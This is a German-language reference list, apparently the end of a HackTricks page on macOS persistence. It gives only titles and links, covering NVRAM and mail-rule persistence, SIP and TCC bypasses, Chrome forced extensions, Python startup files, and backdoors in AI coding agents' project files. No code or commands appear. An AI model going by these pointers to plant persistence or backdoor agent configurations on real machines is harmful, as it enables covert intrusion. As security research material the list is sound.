- [41] [Jenseits der guten alten LaunchAgents - 35 - Persistenz über den NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [E-Mail für Persistenz unter OS X nutzen (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Verdächtige Änderung einer Plist-Datei für Apple-Mail-Regeln (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Bösartige Profile – eine der größten Bedrohungen für Macs (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Die Kunst der Mac-Malware, Bd. 1 - Kap. 0x2 Persistenz (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Analyse von CVE-2024-44243, einem macOS-SIP-Bypass durch Kernel-Erweiterungen (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [RCE und Exfiltration von API-Token über Claude-Code-Projektdateien (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Neue Schwachstelle in GitHub Copilot und Cursor – Hintertür über eine Regeldatei (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Alternative Installationsmethoden (externe Erweiterungen)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [ExtensionInstallForcelist in Chrome auf dem Mac entfernen (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Über das Schreiben von Sudo-Plug-ins (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Ausnutzung von Macs aus der Ferne über benutzerdefinierte URL-Schemata (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Zwei macOS-Persistenztricks durch Missbrauch von Plug-ins (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Minimales CoreMediaIO-DAL-Beispiel (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: Analyse einer Spotlight-basierten macOS-TCC-Schwachstelle (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Dokumentation des Python-Moduls `site` (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Von Spotlight zu Apple Intelligence – Missbrauch eines 0day zum Diebstahl der Daten, auf denen macOS-KI beruht](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Konfigurationsdateien für den Paketstart](https://peps.python.org/pep-0829/)
- [59] [Dokumentation zu Python 3.15 `site` — Einstiegspunkte beim Start](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 und `.start`-Dateien](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
